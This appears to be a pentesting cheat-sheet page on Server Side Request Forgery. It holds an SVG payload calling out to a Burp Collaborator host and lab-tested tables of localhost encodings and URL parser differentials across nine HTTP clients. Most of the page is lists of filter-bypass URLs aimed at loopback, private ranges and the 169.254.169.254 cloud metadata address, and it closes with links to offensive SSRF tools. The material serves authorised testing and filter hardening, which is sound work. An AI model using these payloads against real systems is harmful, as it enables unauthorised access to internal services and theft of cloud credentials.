# Server Side Request Forgery (SSRF)

## Payloads

### SSRF in SVG file

```xml
<?xml version="1.0" encoding="UTF-8" standalone="no"?>
<svg xmlns:svg="http://www.w3.org/2000/svg" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="200" height="200">
    <image height="200" width="200" xlink:href="http://burpcollaborator.com/image.jpeg" />
</svg>
```

## Localhost representations by HTTP client

{% hint style="info" %}
Reproduced in a lab: each URL was requested with nine HTTP clients against a listener on the same machine that reports the address it was reached on. Versions: curl 7.88.1, Python 3.11.2 (urllib, requests 2.28.1), Node.js 18.20.4 (fetch, http), PHP 8.2.36 (file\_get\_contents, curl), Java 17 (`java.net.URL`) and Go 1.19.8 (`net/http`). The lists further down this page are the older collection and include forms that failed here.
{% endhint %}

Which forms reach the local machine depends on the library that performs the request, so identify it first (User-Agent of a request to your server).

| URL | curl | urllib | requests | Node fetch | Node http | PHP fopen | PHP curl | Java | Go |
| --- | --- | --- | --- | --- | --- | --- | --- | --- | --- |
| `http://127.0.0.1/` | Yes | Yes | Yes | Yes | Yes | Yes | Yes | Yes | Yes |
| `http://localhost/` | Yes | Yes | Yes | Yes | Yes | Yes | Yes | Yes | Yes |
| `http://LOCALHOST/` | Yes | Yes | Yes | Yes | Yes | Yes | Yes | Yes | Yes |
| `http://localhost./` | Yes | Yes | Yes | Yes | Yes | Yes | Yes | Yes | Yes |
| `http://127.1/` | Yes | Yes | Yes | Yes | Yes | Yes | Yes | Yes | No |
| `http://127.0.1/` | Yes | Yes | Yes | Yes | Yes | Yes | Yes | Yes | No |
| `http://0/` | Yes | Yes | Yes | Yes | Yes | Yes | Yes | Yes (own IP) | No |
| `http://0.0.0.0/` | Yes | Yes | Yes | Yes | Yes | Yes | Yes | Yes (own IP) | Yes |
| `http://2130706433/` | Yes | Yes | Yes | Yes | Yes | Yes | Yes | Yes | No |
| `http://0x7f000001/` | Yes | Yes | Yes | Yes | Yes | Yes | Yes | No | No |
| `http://0x7f.0.0.1/` | Yes | Yes | Yes | Yes | Yes | Yes | Yes | No | No |
| `http://0x7f.1/` | Yes | Yes | Yes | Yes | Yes | Yes | Yes | No | No |
| `http://0177.0.0.1/` | Yes | Yes | Yes | Yes | Yes | Yes | Yes | No | No |
| `http://017700000001/` | Yes | Yes | Yes | Yes | Yes | Yes | Yes | No | No |
| `http://o177.0.0.1/` | No | No | No | No | No | No | No | No | No |
| `http://0o177.0.0.1/` | No | No | No | No | No | No | No | No | No |
| `http://q177.0.0.1/` | No | No | No | No | No | No | No | No | No |
| `http://127.127.127.127/` | 127.127.127.127 | 127.127.127.127 | 127.127.127.127 | 127.127.127.127 | 127.127.127.127 | 127.127.127.127 | 127.127.127.127 | 127.127.127.127 | 127.127.127.127 |
| `http://127.0.1.3/` | 127.0.1.3 | 127.0.1.3 | 127.0.1.3 | 127.0.1.3 | 127.0.1.3 | 127.0.1.3 | 127.0.1.3 | 127.0.1.3 | 127.0.1.3 |
| `http://127.0.0.0/` | 127.0.0.0 | 127.0.0.0 | 127.0.0.0 | 127.0.0.0 | 127.0.0.0 | 127.0.0.0 | 127.0.0.0 | 127.0.0.0 | 127.0.0.0 |
| `http://[::]/` | Yes | Yes | Yes | Yes | Yes | Yes | Yes | Yes (own IP) | Yes |
| `http://[::1]/` | Yes | Yes | Yes | Yes | Yes | Yes | Yes | Yes | Yes |
| `http://[0000::1]/` | Yes | Yes | Yes | Yes | Yes | Yes | Yes | Yes | Yes |
| `http://[0:0:0:0:0:ffff:127.0.0.1]/` | Yes | Yes | Yes | Yes | Yes | Yes | Yes | Yes | Yes |
| `http://[::ffff:127.0.0.1]/` | Yes | Yes | Yes | Yes | Yes | Yes | Yes | Yes | Yes |
| `http://[::ffff:7f00:1]/` | Yes | Yes | Yes | Yes | Yes | Yes | Yes | Yes | Yes |
| `http://①②⑦.⓪.⓪.①/` | No | No | No | Yes | Yes | No | Yes | No | Yes |
| `http://127。0。0。1/` | No | No | No | Yes | Yes | No | Yes | No | Yes |
| `http://ⓛⓞⓒⓐⓛⓗⓞⓢⓣ/` | No | No | No | Yes | Yes | No | Yes | No | Yes |

* `Yes (own IP)`: Java connected to the machine through the address of its network interface instead of loopback. A service bound only to 127.0.0.1 is not reached that way.
* `127.127.127.127`, `127.0.1.3` and `127.0.0.0` reach loopback with every client: the whole `127.0.0.0/8` range is local.
* The prefixes `o177`, `0o177` and `q177` did not work with any client.
* Go rejects every shortened, decimal, hexadecimal and octal form. Java accepts the shortened and decimal forms but not hexadecimal or octal.
* The Unicode forms (enclosed digits, ideographic full stop) only worked with Node.js, PHP curl and Go.
* `localhost` resolved to `::1` in most clients. A filter that only blocks `127.0.0.1` does not cover it.

### Parser differentials

The same URL sent to different libraries reaches different hosts. Useful when the filter and the request use different parsers. The cell shows the address that received the request.

| URL | curl | urllib | requests | Node fetch | Node http | PHP fopen | PHP curl | Java | Go |
| --- | --- | --- | --- | --- | --- | --- | --- | --- | --- |
| `http://127.1.1.1:80\@127.2.2.2:80/` | 127.2.2.2 | No | 127.1.1.1 | 127.1.1.1 | 127.1.1.1 | 127.2.2.2 | 127.2.2.2 | No | No |
| `http://127.1.1.1:80\@@127.2.2.2:80/` | No | No | 127.1.1.1 | 127.1.1.1 | 127.1.1.1 | 127.2.2.2 | No | No | No |
| `http://127.1.1.1:80:\@@127.2.2.2:80/` | No | No | No | No | No | 127.2.2.2 | No | No | No |
| `http://127.1.1.1:80#\@127.2.2.2:80/` | 127.1.1.1 | 127.1.1.1 | 127.1.1.1 | 127.1.1.1 | 127.1.1.1 | 127.1.1.1 | 127.1.1.1 | 127.1.1.1 | 127.1.1.1 |
| `http://127.1.1.1:80#@127.2.2.2:80/` | 127.1.1.1 | 127.1.1.1 | 127.1.1.1 | 127.1.1.1 | 127.1.1.1 | 127.1.1.1 | 127.1.1.1 | 127.1.1.1 | 127.1.1.1 |
| `http://127.2.2.2:80@127.1.1.1:80/` | 127.1.1.1 | No | 127.1.1.1 | No | 127.1.1.1 | 127.1.1.1 | 127.1.1.1 | 127.1.1.1 | 127.1.1.1 |

With `http://127.1.1.1:80\@127.2.2.2:80/`, Python requests and Node.js connect to the host before the backslash, while curl and PHP connect to the host after the `@`.

## Localhost Bypasses

### Using \[::]

```csharp
http://[::]:80/ #HTTP
http://[::]:25/ #SMTP 
http://[::]:22/ #SSH
http://[::]:3128/ #SQUID
http://0000::1:80/ #HTTP
http://0000::1:25/ #SMTP
http://0000::1:22/ #SSH
http://0000::1:3128/ #SQUID
```

### Using a domain redirection

```csharp
http://spoofed.burpcollaborator.net
http://localtest.me
http://customer1.app.localhost.my.company.127.0.0.1.nip.io
http://mail.ebc.apple.com redirect to 127.0.0.6 == localhost
http://bugbounty.dod.network redirect to 127.0.0.2 == localhost
```

### Using CIDR

```csharp
http://127.127.127.127
http://127.0.1.3
http://127.0.0.0
```

### Using decimal IP location

```csharp
http://2130706433/ = http://127.0.0.1
http://3232235521/ = http://192.168.0.1
http://3232235777/ = http://192.168.1.1
http://2852039166/  = http://169.254.169.254
```

### Using Octal IP

```csharp
http://0177.0.0.1/ = http://127.0.0.1
http://o177.0.0.1/ = http://127.0.0.1
http://0o177.0.0.1/ = http://127.0.0.1
http://q177.0.0.1/ = http://127.0.0.1
```

### Using IPv6/IPv4 Address Embedding

```csharp
http://[0:0:0:0:0:ffff:127.0.0.1]

#Cloud Metadata
http://[::ffff:169.254.169.254]
http://[0:0:0:0:0:ffff:169.254.169.254]
```

### Using malformed urls

```csharp
localhost:+11211aaa
localhost:00011211aaaa
```

### Using weird address

```csharp
http://0/
http://127.1
http://127.0.1
```

### Using enclosed alphanumerics

```csharp
http://ⓔⓧⓐⓜⓟⓛⓔ.ⓒⓞⓜ = example.com

List:
① ② ③ ④ ⑤ ⑥ ⑦ ⑧ ⑨ ⑩ ⑪ ⑫ ⑬ ⑭ ⑮ ⑯ ⑰ ⑱ ⑲ ⑳ ⑴ ⑵ ⑶ ⑷ ⑸ ⑹ ⑺ ⑻ ⑼ ⑽ ⑾ ⑿ ⒀ ⒁ ⒂ ⒃ ⒄ ⒅ ⒆ ⒇ ⒈ ⒉ ⒊ ⒋ ⒌ ⒍ ⒎ ⒏ ⒐ ⒑ ⒒ ⒓ ⒔ ⒕ ⒖ ⒗ ⒘ ⒙ ⒚ ⒛ ⒜ ⒝ ⒞ ⒟ ⒠ ⒡ ⒢ ⒣ ⒤ ⒥ ⒦ ⒧ ⒨ ⒩ ⒪ ⒫ ⒬ ⒭ ⒮ ⒯ ⒰ ⒱ ⒲ ⒳ ⒴ ⒵ Ⓐ Ⓑ Ⓒ Ⓓ Ⓔ Ⓕ Ⓖ Ⓗ Ⓘ Ⓙ Ⓚ Ⓛ Ⓜ Ⓝ Ⓞ Ⓟ Ⓠ Ⓡ Ⓢ Ⓣ Ⓤ Ⓥ Ⓦ Ⓧ Ⓨ Ⓩ ⓐ ⓑ ⓒ ⓓ ⓔ ⓕ ⓖ ⓗ ⓘ ⓙ ⓚ ⓛ ⓜ ⓝ ⓞ ⓟ ⓠ ⓡ ⓢ ⓣ ⓤ ⓥ ⓦ ⓧ ⓨ ⓩ ⓪ ⓫ ⓬ ⓭ ⓮ ⓯ ⓰ ⓱ ⓲ ⓳ ⓴ ⓵ ⓶ ⓷ ⓸ ⓹ ⓺ ⓻ ⓼ ⓽ ⓾ ⓿
```

### Against a weak parser

```csharp
http://127.1.1.1:80\@127.2.2.2:80/
http://127.1.1.1:80\@@127.2.2.2:80/
http://127.1.1.1:80:\@@127.2.2.2:80/
http://127.1.1.1:80#\@127.2.2.2:80/
```

## References

{% embed url="https://github.com/tarunkant/Gopherus" %}
Gopherus - Tool to generate gopher link for exploiting SSRF and gaining RCE in various servers
{% endembed %}

{% embed url="https://github.com/knassar702/lorsrf" %}
lorsrf - SSRF parameter bruteforce (use scant3r module instead)
{% endembed %}

{% embed url="https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Request%20Forgery#bypass-localhost-with-cidr" %}
SSRF Payloads Repository
{% endembed %}

